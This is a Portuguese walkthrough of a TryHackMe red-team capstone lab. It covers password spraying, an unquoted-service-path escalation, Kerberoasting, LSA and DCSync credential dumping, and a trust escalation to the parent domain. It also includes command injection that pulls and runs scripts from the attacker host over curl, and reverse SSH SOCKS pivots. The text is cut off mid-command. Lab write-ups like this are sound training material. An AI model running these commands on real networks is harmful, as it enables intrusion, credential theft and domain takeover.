# Red Team Capstone Challenge - guia de resolução

Sala: [Red Team Capstone Challenge](https://tryhackme.com/room/redteamcapstonechallenge) · Tipo: Challenge / Network · Dificuldade: Hard

Este caminho usa a Kali local e a rede da própria sala. A AttackBox não é necessária. O número `X` em `10.200.X.0/24`, os GUIDs das provas e as credenciais emitidas pelo e-Citizen pertencem à sua instância. Leia a instrução da prova ativa antes de gravar qualquer arquivo. Use `10.200.X.250` somente para o registro e a validação oficiais.

## Tarefa 1, pergunta 1 - I am ready to start my capstone challenge journey.

Leia o escopo do capstone e identifique a rede e o portal e-Citizen apresentados no diagrama. Marque a etapa inicial.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - I understand the project and have read the scope.

Confira as regras de escopo, o formato de prova por GUID e o mecanismo de entrega da flag por e-mail antes de registrar sua conta.

Resposta: sem entrada; clique em **Check**.

## 1. Entrar na rede e registrar-se no e-Citizen

Inicie a rede da sala, baixe o perfil VPN de **Redteamcapstonechallenge** e conecte a Kali. Verifique a rota para a subnet exibida no diagrama:

```bash
sudo openvpn --config redteamcapstonechallenge.ovpn
ip -brief address
ip route get 10.200.X.250
```

O portal e-Citizen da sala atende em SSH. O login SSH apenas abre o menu; nele, escolha `1` para registrar o seu nome do TryHackMe. Guarde **exatamente a capitalização** do nome, a senha gerada e o endereço de e-mail. Em retornos posteriores, escolha `2` e autentique-se com esse nome e a senha gerada.

```bash
ssh e-citizen@10.200.X.250
# senha de transporte informada pela sala: stabilitythroughcurrency
```

Em `Submit proof of compromise`, o e-Citizen informa o host, o arquivo e um GUID para cada prova. A primeira linha desse arquivo deve ser o GUID da **prova atual**. Quando o portal responder `Well done! Check your email!`, busque a mensagem nova no IMAP do laboratório:

```bash
curl --user '<EMAIL_GERADO>:<SENHA_GERADA>' \
  -X 'SEARCH ALL' imap://10.200.X.11/INBOX
curl --user '<EMAIL_GERADO>:<SENHA_GERADA>' \
  -X 'FETCH <NUMERO> BODY[]' imap://10.200.X.11/INBOX
```

Anote o título da mensagem e associe cada flag ao campo de mesmo número no painel da sala. Se a rede for recriada, entre na mesma conta do e-Citizen e use a opção de recriar a caixa postal indicada pelo próprio portal.

### Tarefa 2, pergunta 2 - I will register for the challenge and verify that my access is working before moving on.

Registre o nome no e-Citizen, teste o segundo login com a senha gerada e confirme que o IMAP abre a caixa postal da conta criada.

Resposta: sem entrada; clique em **Check**.

## 2. Descobrir uma conta corporativa e obter a VPN interna

O diagrama mostra o site corporativo em `.13`, o portal VPN corporativo em `.12` e o servidor de e-mail em `.11`. Enumere apenas esses endereços e a subnet informada pela sala. A página `Meet the team` no site publica fotos com nomes de arquivo como `laura.wood.jpeg` e `mohammad.ahmed.jpeg`; a regra de endereços segue `nome.sobrenome@corp.thereserve.loc`. O pacote de arquivos da tarefa contém `password_base_list.txt` e `password_policy.txt`.

```bash
nmap -Pn -sV -p 22,25,80,110,143,3389 10.200.X.11-13
curl -s -H 'Host: web.thereserve.loc' \
  http://10.200.X.13/october/index.php/demo/meettheteam \
  | grep -oE '[a-z]+\.[a-z]+\.jpeg' | sort -u
```

Monte `usuarios.txt` com os endereços derivados desses nomes. A política exige no mínimo oito caracteres, número e caractere especial. A lista base da sala contém `Password`; acrescentar um dígito e um dos caracteres especiais da política produziu senhas que foram validadas no SMTP público (`.11:25`). Crie os candidatos a partir do **arquivo fornecido pela sala** e teste somente os usuários enumerados:

```bash
while IFS= read -r base; do
  for digit in {0..9}; do
    for special in '!' '@' '#' '$' '%'; do
      printf '%s%s%s\n' "$base" "$digit" "$special"
    done
  done
done < password_base_list.txt | sort -u > senhas.txt

hydra -L usuarios.txt -P senhas.txt 10.200.X.11 smtp
```

Na instância testada, `laura.wood` e `mohammad.ahmed` tiveram credenciais válidas. O par de Laura abriu o portal VPN corporativo; o de Mohammad abriu o WRK1 por RDP **depois** de conectar a VPN corporativa. Se o laboratório tiver outros valores, substitua-os pelos que você validou.

O formulário do portal VPN corporativo usa **GET**. Envie usuário e senha como parâmetros, preserve o cookie e solicite o perfil `.ovpn` com o mesmo usuário:

```bash
curl -si -G -c /tmp/corp.cookie \
  --data-urlencode 'user=laura.wood@corp.thereserve.loc' \
  --data-urlencode 'password=<SENHA_DE_LAURA>' \
  http://10.200.X.12/login.php

curl -sG -b /tmp/corp.cookie \
  --data-urlencode 'filename=laura.wood@corp.thereserve.loc' \
  http://10.200.X.12/requestvpn.php -o /tmp/corp.ovpn
sudo openvpn --config /tmp/corp.ovpn
ip route
```

Essa segunda VPN fornece acesso às estações corporativas WRK1 (`.21`) e WRK2 (`.22`). Não confunda a VPN de entrada da sala com a VPN corporativa obtida no portal.

## 3. Provas 1 a 3: estação corporativa

Conecte-se ao WRK1 usando a conta corporativa validada. O acesso RDP foi reproduzido na Kali; o IP específico vem do diagrama da sua instância.

```bash
mkdir -p /tmp/capstone-share
xfreerdp /v:10.200.X.21 /u:mohammad.ahmed \
  /d:corp.thereserve.loc /p:'<SENHA_VALIDADA>' /cert:tofu \
  /drive:share,/tmp/capstone-share
```

Para cada prova, peça primeiro o GUID ao e-Citizen. Nas provas iniciais, ele requisitou um arquivo `C:\Windows\Temp\<USUARIO_THM>.txt` em uma estação corporativa. Escreva apenas o GUID recebido para aquela prova, confirme o conteúdo e responda `Y` no menu. O mesmo nome de arquivo pode ser reutilizado pela prova seguinte **depois** de anotar a flag anterior.

```powershell
$proof = '<GUID_FORNECIDO_AGORA>'
$file  = 'C:\Windows\Temp\<USUARIO_THM>.txt'
Set-Content -Path $file -Value $proof
Get-Content $file
```

Cheque o nome do host no menu: `WRK1` e `WRK2` são máquinas distintas. A prova 3 da execução anterior foi aceita mesmo quando a conta pôde escrever na pasta protegida mas não conseguiu ler o arquivo de volta. A confirmação do e-Citizen e o e-mail são os sinais finais de sucesso.

### Tarefa 3, pergunta 1 - Flag-1: Breaching the Perimeter

Solicite o GUID da prova 1 no e-Citizen, escreva-o no arquivo e host especificados pelo menu, confirme o conteúdo e responda `Y`. Leia no IMAP a mensagem emitida para essa prova.

Resposta: `THM{188...}`

### Tarefa 3, pergunta 2 - Flag-2: Breaching Active Directory

Peça o GUID novo da prova 2. Atualize o arquivo no host que o e-Citizen indicar e aguarde a confirmação. A flag vem na **nova** mensagem IMAP; não reutilize o e-mail da prova 1.

Resposta: `THM{feb...}`

### Tarefa 3, pergunta 3 - Flag-3: Foothold on Corporate Division Tier 2 Infrastructure

Repita com o GUID próprio da prova 3 no host corporativo indicado. Confira nome do host e caminho antes de confirmar; WRK1 e WRK2 são distintos. Leia a terceira mensagem do IMAP.

Resposta: `THM{0ad...}`

## Tarefa 3, pergunta 4 - Flag-4: Administrative access to Corporate Division Tier 2 Infrastructure

No WRK1, o serviço `Backup` é executado como `LocalSystem`. Consulte primeiro o caminho do binário e as permissões da pasta:

```powershell
sc.exe qc Backup
Get-CimInstance Win32_Service -Filter "Name='Backup'" |
  Select-Object Name,StartName,PathName,State
icacls 'C:\Backup Service'
```

O caminho configurado não tem aspas e passa por `C:\Backup Service\Full Backup\backup.exe`. O Windows tenta também `C:\Backup Service\Full.exe`; a pasta superior permite gravar esse arquivo. Um programa mínimo evita depender de shell reversa. Substitua nome e GUID pelos dados da **prova 4** do seu cadastro:

```powershell
$src = @'
using System.IO;
public class Proof {
    public static void Main() {
        File.WriteAllText(@"C:\Users\Administrator\<USUARIO_THM>.txt", "<GUID_DA_PROVA_4>");
    }
}
'@
Add-Type -TypeDefinition $src `
  -OutputAssembly 'C:\Backup Service\Full.exe' `
  -OutputType ConsoleApplication
Start-Service Backup
```

O gerenciador pode exibir erro porque esse pequeno executável não implementa o protocolo de serviço. Isso não prova falha: confira a presença do arquivo pelo e-Citizen. Após concluir as provas que dependem do WRK1, remova `Full.exe` e demais arquivos criados, preservando o binário original do serviço.

Resposta: `THM{254...}`

## Tarefa 3, pergunta 5 - Flag-5: Foothold on Corporate Division Tier 1 Infrastructure

O próximo host não é acessível diretamente pela segunda VPN. A partir do WRK1, `svcScanning` possui execução remota no `SERVER1` (`.31`). A conta aparece na enumeração do Active Directory com SPN. É possível solicitar seu tíquete de serviço **dentro do WRK1** com `Invoke-Kerberoast`, copiar somente o hash para a Kali e testá-lo com a lista de senhas da sala. A tentativa direta da Kali ao controlador corporativo pode falhar porque a VPN corporativa dá rota apenas às estações.

```powershell
Import-Module .\Invoke-Kerberoast.ps1
Invoke-Kerberoast -OutputFormat Hashcat |
  ForEach-Object { $_.Hash } |
  Set-Content -Encoding Ascii '\\tsclient\share\tgs.hash'
```

```bash
grep 'svcScanning' /tmp/capstone-share/tgs.hash > svcScanning.hash
hashcat -m 13100 svcScanning.hash senhas.txt
hashcat -m 13100 svcScanning.hash --show
```

Na execução testada, a senha correspondia a um candidato da lista base. A verificação da permissão usa:

```powershell
$secure = ConvertTo-SecureString '<SENHA_SVCSCANNING>' -AsPlainText -Force
$cred = [pscredential]::new('svcScanning@corp.thereserve.loc', $secure)
Invoke-Command -ComputerName server1.corp.thereserve.loc `
  -Credential $cred -ScriptBlock { whoami; hostname }
```

Solicite o GUID da prova 5 no e-Citizen. A execução atual pediu o arquivo `C:\Windows\Temp\<USUARIO_THM>.txt` no `SERVER1`. A partir do PowerShell do WRK1, grave e releia o arquivo remotamente:

```powershell
$username = '<USUARIO_THM>'
$guid = '<GUID_DA_PROVA_5>'
Invoke-Command -ComputerName server1.corp.thereserve.loc `
  -Credential $cred -ArgumentList $username,$guid -ScriptBlock {
    param($username,$guid)
    $path = "C:\Windows\Temp\${username}.txt"
    Set-Content -Path $path -Value $guid
    Get-Content -Path $path
  }
```

Confirme `Y` no e-Citizen e leia o e-mail novo.

Resposta: `THM{309...}`

## Tarefa 3, pergunta 6 - Flag-6: Administrative access to Corporate Division Tier 1 Infrastructure

O e-Citizen pede outro GUID na mesma máquina, agora em `C:\Users\Administrator\<USUARIO_THM>.txt`. A conta `svcScanning` já validada pode escrever ali. A partir do WRK1, use a credencial `$cred` da etapa anterior e o novo GUID, sem reutilizar o da prova 5:

```powershell
$username = '<USUARIO_THM>'
$guid = '<GUID_DA_PROVA_6>'
Invoke-Command -ComputerName server1.corp.thereserve.loc `
  -Credential $cred -ArgumentList $username,$guid -ScriptBlock {
    param($username,$guid)
    $path = "C:\Users\Administrator\${username}.txt"
    Set-Content -Path $path -Value $guid
    Get-Content -Path $path
  }
```

Confirme `Y` no e-Citizen e recupere a mensagem seguinte.

Resposta: `THM{13b...}`

## Preparação para o CORPDC - Pivô temporário

A segunda VPN dá acesso direto às estações, mas a Kali não alcança a porta 445 do `CORPDC` (`.102`). O portal VPN **corporativo** (`.12`) tem uma injeção de comandos no parâmetro `filename` de `requestvpn.php`: uma substituição `$(...)` é executada no host do portal. Confirme isso com um retorno HTTP ao endereço da Kali na interface da primeira VPN; use apenas a instância da sua sala.

No exemplo abaixo, `KALI_IP` é o endereço da interface VPN de entrada da sala, e não o endereço da VPN corporativa. Os dois pequenos scripts são servidos por HTTP a partir da Kali. O primeiro cria uma chave SSH temporária **no host do portal** e devolve apenas sua chave pública no caminho `/key/<BASE64>`. O servidor HTTP responderá `404` a esse caminho; a linha de acesso no console contém o valor a decodificar. Versões parametrizadas estão nos [arquivos auxiliares](#arquivos-auxiliares); os blocos abaixo mostram como construí-los sem depender do clone do repositório.

```bash
export KALI_IP='<IP_DA_KALI_NA_VPN_DA_SALA>'
mkdir -p /tmp/capstone-pivot && cd /tmp/capstone-pivot
cat > pivot.sh <<SH
#!/bin/sh
set -eu
ssh-keygen -q -t ed25519 -N '' -f /tmp/capstone-vpn-pivot
pub=\$(base64 -w0 /tmp/capstone-vpn-pivot.pub)
curl -sS --max-time 5 "http://$KALI_IP:8088/key/\$pub" >/dev/null || true
SH
python3 -m http.server 8088 --bind "$KALI_IP" > /tmp/capstone-http.log 2>&1 &
echo $! > /tmp/capstone-http.pid
```

Com o cookie válido obtido na etapa 2, execute o script por meio do parâmetro vulnerável. A barra antes de `$(...)` impede a execução na Kali; `--data-urlencode` entrega a expressão ao portal.

```bash
curl -sG -b /tmp/corp.cookie \
  --data-urlencode "filename=\$(curl -fsS http://$KALI_IP:8088/pivot.sh|sh)" \
  http://10.200.X.12/requestvpn.php >/dev/null
grep '/key/' /tmp/capstone-http.log | tail -1
```

Copie o segmento `<BASE64>` exibido na linha do log após `/key/`. Na Kali, decodifique-o e adicione **somente essa linha** ao `authorized_keys` do usuário que receberá a conexão. Guarde uma cópia da linha para removê-la no final:

```bash
printf '%s' '<BASE64_DO_LOG>' | base64 -d > /tmp/capstone-pivot.pub
install -d -m 700 ~/.ssh
cat /tmp/capstone-pivot.pub >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
sudo service ssh start
```

Crie `run.sh` no mesmo diretório servido pelo HTTP, com `KALI_IP` substituído no momento da criação. O `-R 1081` ativa um SOCKS reverso local na Kali; a chave privada continua no host `.12`.

```bash
cat > run.sh <<SH
#!/bin/sh
ssh -fN -i /tmp/capstone-vpn-pivot -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/tmp/capstone-vpn-known-hosts -o BatchMode=yes -o ExitOnForwardFailure=yes -R 1081 kali@$KALI_IP
SH
curl -sG -b /tmp/corp.cookie \
  --data-urlencode "filename=\$(curl -fsS http://$KALI_IP:8088/run.sh|sh)" \
  http://10.200.X.12/requestvpn.php >/dev/null
ss -ltnp | grep ':1081'
```

Configure o `proxychains4` para esse SOCKS e teste uma porta do domínio corporativo antes de usar Impacket:

```bash
cat > /tmp/capstone-proxy.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1081
EOF
proxychains4 -f /tmp/capstone-proxy.conf nc -zvw4 10.200.X.102 445
```

Esse pivô foi reproduzido na instância atual. Ao finalizar, encerre o processo SSH reverso no host `.12`, remova **apenas a linha** acrescentada ao `authorized_keys` da Kali e apague os scripts e chaves temporários. Não deixe um acesso permanente no laboratório.

## Tarefa 3, pergunta 7 - Flag-7: Foothold on Corporate Division Tier 0 Infrastructure

Uma conta de serviço `svcBackups` do domínio corporativo tem permissão de DCSync. A senha está num segredo LSA `_SC_SYNC` do `SERVER1`. Com a conta `svcScanning` obtida na etapa 5 e o SOCKS da etapa 7, a extração foi reproduzida na instância atual. Para impedir que a leitura de credenciais em cache retarde essa consulta, copie o exemplo do Impacket para `/tmp` e desative **apenas** `dumpCachedHashes()` nessa cópia; o restante da instalação não é alterado:

```bash
cp /usr/share/doc/python3-impacket/examples/secretsdump.py \
  /tmp/capstone-secrets-direct.py
sed -i 's/self.__LSASecrets.dumpCachedHashes()/pass  # skip cached logons/' \
  /tmp/capstone-secrets-direct.py
grep -F 'pass  # skip cached logons' /tmp/capstone-secrets-direct.py
timeout 85s proxychains4 -f /tmp/capstone-proxy.conf \
  python3 /tmp/capstone-secrets-direct.py -skip-sam \
  'corp.thereserve.loc/svcScanning:<SENHA_SVCSCANNING>@10.200.X.31' \
  > /tmp/capstone-server1-lsa.txt
grep -A3 '_SC_SYNC' /tmp/capstone-server1-lsa.txt
```

O bloco `_SC_SYNC` revela a senha de `svcBackups`. Use esse valor somente no laboratório para consultar **somente** `CORP/Administrator` no controlador `.102`:

```bash
proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-secretsdump -just-dc-user CORP/Administrator \
  'corp.thereserve.loc/svcBackups:<SENHA_SVCBACKUPS>@10.200.X.102'
```

Anote o hash NT de `Administrator` retornado pelo comando. Solicite a prova 7 no e-Citizen e grave o GUID **desta prova** no arquivo `C:\Windows\Temp\<USUARIO_THM>.txt` do `CORPDC`. `wmiexec` aceita o hash e usa o PowerShell remoto para evitar que um redirecionamento `>` seja consumido pela própria ferramenta:

```bash
proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN> \
  CORP/Administrator@10.200.X.102 \
  'powershell.exe -NoProfile -Command Set-Content -Path C:\Windows\Temp\<USUARIO_THM>.txt -Value <GUID_7>'
proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN> \
  CORP/Administrator@10.200.X.102 \
  'type C:\Windows\Temp\<USUARIO_THM>.txt'
```

Confirme `Y` no e-Citizen e leia o e-mail da prova 7.

Resposta: `THM{703...}`

### Tarefa 3, pergunta 8 - Flag-8: Administrative access to Corporate Division Tier 0 Infrastructure

Peça então a prova 8: o host continua sendo `CORPDC`, mas o arquivo passa para `C:\Users\Administrator\<USUARIO_THM>.txt` e **o GUID muda**. Execute os mesmos dois comandos com esse caminho e o novo GUID; depois valide no portal e busque o e-mail da prova 8.

Resposta: `THM{bd4...}`

Apague `/tmp/capstone-server1-lsa.txt` ao terminar a análise: ele contém outros dados sensíveis da instância além da senha usada nesta etapa.

## Rota adicional: do CORPDC ao domínio raiz

O SOCKS do portal `.12` permitiu alcançar o CORPDC, mas o ROOTDC (`.100`) ficou acessível a partir de um **segundo** SOCKS, desta vez iniciado no próprio CORPDC. Essa rota foi testada na instância atual e serve para as provas posteriores do domínio raiz. Não é preciso fixar os SIDs da execução de outra pessoa.

Gere outra chave temporária na Kali e autorize somente sua linha pública no SSH local:

```bash
ssh-keygen -q -t ed25519 -N '' -f /tmp/corp_pivot_key
cat /tmp/corp_pivot_key.pub >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

Transfira a **chave privada recém-gerada** ao CORPDC pelo SMB alcançado pelo primeiro SOCKS. No prompt interativo de `impacket-smbclient`, os comandos abaixo usam o compartilhamento administrativo do controlador:

```bash
proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_CORP> \
  CORP/Administrator@10.200.X.102
```

No prompt do `smbclient`:

```text
use C$
cd Windows
cd Temp
put /tmp/corp_pivot_key
```

Restringa a ACL da cópia no controlador. Confirme primeiro uma conexão SSH simples **do CORPDC para a Kali**, depois deixe o SSH criar o SOCKS reverso na porta 1082 da Kali:

```bash
proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_CORP> \
  CORP/Administrator@10.200.X.102 \
  'icacls C:\Windows\Temp\corp_pivot_key /inheritance:r /grant:r CORP\Administrator:F'

proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_CORP> \
  CORP/Administrator@10.200.X.102 \
  'ssh -i C:\Windows\Temp\corp_pivot_key -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=C:\Windows\Temp\corp_known_hosts kali@<KALI_IP> whoami'

proxychains4 -f /tmp/capstone-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_CORP> \
  CORP/Administrator@10.200.X.102 \
  'ssh -fN -i C:\Windows\Temp\corp_pivot_key -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=C:\Windows\Temp\corp_known_hosts -o ExitOnForwardFailure=yes -o ServerAliveInterval=30 -R 1082 kali@<KALI_IP>'
```

Na Kali, veja a escuta em `127.0.0.1:1082` e teste o ROOTDC pelo segundo proxy:

```bash
cat > /tmp/corp-proxy.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1082
EOF
ss -ltnp | grep ':1082'
proxychains4 -f /tmp/corp-proxy.conf nc -zvw4 10.200.X.100 445
```

`impacket-lookupsid` permite conferir o SID do domínio corporativo no CORPDC; a relação de confiança com o domínio raiz aparece no AD como `trustedDomain`. O `impacket-raiseChild` usa essa relação para montar o ingresso com `ExtraSID` do grupo Enterprise Admins (RID `519`), atravessar o trust e recuperar o hash da conta administrativa do domínio pai. Na execução atual, ele fez essa descoberta automaticamente; não houve necessidade de escrever SIDs manualmente nem alterar a biblioteca Impacket.

```bash
proxychains4 -f /tmp/corp-proxy.conf \
  impacket-raiseChild -hashes :<NT_HASH_ADMIN_CORP> \
  -w /tmp/root-tgt.ccache corp.thereserve.loc/Administrator

proxychains4 -f /tmp/corp-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_ROOT> \
  thereserve.loc/Administrator@10.200.X.100 whoami
```

O `whoami` retornou `thereserve\administrator`, confirmando a rota ao ROOTDC. **Isso comprova acesso; não equivale a aceitar as provas 15 e 16 no e-Citizen.** Para essas provas, aguarde os GUIDs e caminhos emitidos para seu cadastro. Mantenha esse pivô ativo enquanto precisar dele nas etapas bancárias; ao terminar o laboratório, encerre os túneis e remova as chaves temporárias e o ingresso `/tmp/root-tgt.ccache`.

## Preparação para a divisão bancária - BANKDC e WORK2

O ROOTDC alcança a divisão bancária. Na execução atual, um terceiro SOCKS reverso, iniciado no ROOTDC e recebido na Kali pela porta `1083`, permitiu consultar o BANKDC (`.101`) e o WORK2 (`.52`). **WORK2 bancário `.52` é diferente do WRK2 corporativo `.22`.** A mesma chave temporária da etapa anterior pode ser reutilizada durante o laboratório, pois sua linha pública já está autorizada na Kali.

Transfira `/tmp/corp_pivot_key` ao `C:\Windows\Temp` do ROOTDC pelo SMB via segundo proxy:

```bash
proxychains4 -f /tmp/corp-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_ROOT> \
  thereserve.loc/Administrator@10.200.X.100
```

No prompt:

```text
use C$
cd Windows
cd Temp
put /tmp/corp_pivot_key
```

Restrinja a ACL e inicie o SSH reverso no ROOTDC, ainda pela rota `1082`:

```bash
proxychains4 -f /tmp/corp-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_ROOT> \
  thereserve.loc/Administrator@10.200.X.100 \
  'icacls C:\Windows\Temp\corp_pivot_key /inheritance:r /grant:r THERESERVE\Administrator:F'

proxychains4 -f /tmp/corp-proxy.conf \
  impacket-wmiexec -hashes :<NT_HASH_ADMIN_ROOT> \
  thereserve.loc/Administrator@10.200.X.100 \
  'ssh -fN -i C:\Windows\Temp\corp_pivot_key -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=C:\Windows\Temp\root_known_hosts -o ExitOnForwardFailure=yes -o ServerAliveInterval=30 -R 1083 kali@<KALI_IP>'
```

Na Kali, configure e teste o terceiro proxy:

```bash
cat > /tmp/root-proxy.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1083
EOF
ss -ltnp | grep ':1083'
proxychains4 -f /tmp/root-proxy.conf nc -zvw4 10.200.X.101 445
proxychains4 -f /tmp/root-proxy.conf nc -zvw4 10.200.X.52 445
```

O hash `THERESERVE\Administrator` devolvido por `raiseChild` autenticou no BANKDC e permitiu consultar somente `BANK/Administrator` via DCSync:

```bash
proxychains4 -f /tmp/root-proxy.conf \
  impacket-secretsdump -hashes :<NT_HASH_ADMIN_ROOT> \
  -just-dc-user BANK/Administrator \
  'thereserve.loc/Administrator@10.200.X.101'
```

Guarde o hash NT bancário para a etapa seguinte. A execução atual **não exigiu criar uma conta administrativa temporária no banco**.

## Tarefa 3, pergunta 9 - Flag-9: Foothold on Bank Division Tier 2 Infrastructure

Peça ao e-Citizen o GUID da prova 9. Ele solicitou `C:\Windows\Temp\<USUARIO_THM>.txt` no WORK2 bancário. Crie um arquivo local com esse GUID na primeira linha e use o hash `BANK/Administrator` no SMB do WORK2:

```bash
printf '%s\n' '<GUID_DA_PROVA_9>' > /tmp/<USUARIO_THM>.txt
proxychains4 -f /tmp/root-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_BANK> \
  bank.thereserve.loc/Administrator@10.200.X.52
```

No prompt do `smbclient`:

```text
use C$
cd Windows
cd Temp
put /tmp/<USUARIO_THM>.txt
get <USUARIO_THM>.txt
```

Confira o conteúdo baixado e confirme a prova 9 no e-Citizen.

Resposta: `THM{a00...}`

### Tarefa 3, pergunta 10 - Flag-10: Administrative access to Bank Division Tier 2 Infrastructure

A prova 10 pede `C:\Users\Administrator\<USUARIO_THM>.txt` no **mesmo host**, mas fornece outro GUID. Na instância atual, a pasta `C:\Users\Administrator` não existia no WORK2 e precisou ser criada pelo SMB. Substitua o conteúdo do arquivo local pelo novo GUID:

```bash
printf '%s\n' '<GUID_DA_PROVA_10>' > /tmp/<USUARIO_THM>.txt
```

No mesmo `smbclient`:

```text
use C$
cd Users
mkdir Administrator
cd Administrator
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Se `mkdir` indicar que a pasta já existe, siga para `cd Administrator`. Confira o GUID mostrado por `cat`, valide a prova no e-Citizen e leia o e-mail seguinte.

Resposta: `THM{111...}`

## Tarefa 3, pergunta 11 - Flag-11: Foothold on Bank Division Tier 1 Infrastructure

O próximo host indicado pelo e-Citizen é `JMP` (`.61`), acessível com o mesmo hash `BANK/Administrator` pelo SOCKS do ROOTDC (`1083`). A prova 11 pede o GUID novo em `C:\Windows\Temp\<USUARIO_THM>.txt`:

```bash
printf '%s\n' '<GUID_DA_PROVA_11>' > /tmp/<USUARIO_THM>.txt
proxychains4 -f /tmp/root-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_BANK> \
  bank.thereserve.loc/Administrator@10.200.X.61
```

No prompt SMB:

```text
use C$
cd Windows
cd Temp
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Após conferir o GUID, valide a prova 11 no e-Citizen e leia o e-mail.

Resposta: `THM{950...}`

### Tarefa 3, pergunta 12 - Flag-12: Administrative access to Bank Division Tier 1 Infrastructure

A prova 12 usa o **mesmo JMP**, mas exige outro GUID em `C:\Users\Administrator\<USUARIO_THM>.txt`. Na instância testada, a pasta `Administrator` não existia e foi criada pelo mesmo cliente SMB:

```bash
printf '%s\n' '<GUID_DA_PROVA_12>' > /tmp/<USUARIO_THM>.txt
```

De volta ao prompt SMB da prova 11, ainda em `Windows\Temp`:

```text
cd ..
cd ..
cd Users
mkdir Administrator
cd Administrator
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Se o diretório já existir na sua instância, continue com `cd Administrator`. Confirme a prova 12 e leia o e-mail seguinte.

Resposta: `THM{347...}`

## Tarefa 3, pergunta 13 - Flag-13: Foothold on Bank Division Tier 0 Infrastructure

O controlador bancário é `BANKDC` (`.101`). Use o mesmo hash `BANK/Administrator` das etapas anteriores e o proxy do ROOTDC (`1083`). A prova 13 pede seu GUID novo em `C:\Windows\Temp\<USUARIO_THM>.txt`:

```bash
printf '%s\n' '<GUID_DA_PROVA_13>' > /tmp/<USUARIO_THM>.txt
proxychains4 -f /tmp/root-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_BANK> \
  bank.thereserve.loc/Administrator@10.200.X.101
```

No prompt SMB:

```text
use C$
cd Windows
cd Temp
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Confirme a prova 13 no e-Citizen e leia o e-mail.

Resposta: `THM{2d2...}`

### Tarefa 3, pergunta 14 - Flag-14: Administrative access to Bank Division Tier 0 Infrastructure

Para a prova 14, substitua o GUID do arquivo local pelo valor novo e use `C:\Users\Administrator\<USUARIO_THM>.txt`. Na instância testada, a pasta `Administrator` **já existia** no BANKDC:

```bash
printf '%s\n' '<GUID_DA_PROVA_14>' > /tmp/<USUARIO_THM>.txt
```

No mesmo cliente SMB, ainda em `Windows\Temp`:

```text
cd ..
cd ..
cd Users
cd Administrator
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Confirme a prova 14 no e-Citizen e leia o e-mail seguinte.

Resposta: `THM{fbf...}`

## Tarefa 3, pergunta 15 - Flag-15: Foothold on Parent Domain

O ROOTDC (`.100`) já pode ser acessado com o hash `THERESERVE\Administrator` obtido por `raiseChild`. O segundo SOCKS (`1082`, via CORPDC) é suficiente para o SMB desse host. A prova 15 pede `C:\Windows\Temp\<USUARIO_THM>.txt` com seu GUID novo:

```bash
printf '%s\n' '<GUID_DA_PROVA_15>' > /tmp/<USUARIO_THM>.txt
proxychains4 -f /tmp/corp-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_ROOT> \
  thereserve.loc/Administrator@10.200.X.100
```

No prompt SMB:

```text
use C$
cd Windows
cd Temp
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Após confirmar o GUID no arquivo remoto, valide a prova 15 no e-Citizen e leia o e-mail.

Resposta: `THM{ee8...}`

### Tarefa 3, pergunta 16 - Flag-16: Administrative access to Parent Domain

Para a prova 16, o GUID muda e o caminho passa a `C:\Users\Administrator\<USUARIO_THM>.txt`. A pasta `Administrator` já existia no ROOTDC da execução atual:

```bash
printf '%s\n' '<GUID_DA_PROVA_16>' > /tmp/<USUARIO_THM>.txt
```

No mesmo cliente SMB, ainda em `Windows\Temp`:

```text
cd ..
cd ..
cd Users
cd Administrator
put /tmp/<USUARIO_THM>.txt
cat <USUARIO_THM>.txt
```

Valide a prova 16 no e-Citizen e recupere o e-mail seguinte.

Resposta: `THM{354...}`

## Preparação para as provas SWIFT - Rota pelo JMP

A aplicação `swift.bank.thereserve.loc` atende no host bancário `.201`, mas a Kali não o alcança diretamente. O jump host `JMP` (`.61`) alcança o serviço. Pela rota SOCKS do ROOTDC (`1083`) e com o hash administrativo do banco, crie um encaminhamento temporário no próprio JMP, da porta `8080` para `.201:80`. A regra de firewall restringe a origem ao ROOTDC (`.100`), por onde passa o terceiro SOCKS:

```bash
proxychains4 -f /tmp/root-proxy.conf netexec winrm 10.200.X.61 \
  -d bank.thereserve.loc -u Administrator -H <NT_HASH_ADMIN_BANK> \
  -X 'netsh interface portproxy add v4tov4 listenport=8080 listenaddress=10.200.X.61 connectport=80 connectaddress=10.200.X.201'

proxychains4 -f /tmp/root-proxy.conf netexec winrm 10.200.X.61 \
  -d bank.thereserve.loc -u Administrator -H <NT_HASH_ADMIN_BANK> \
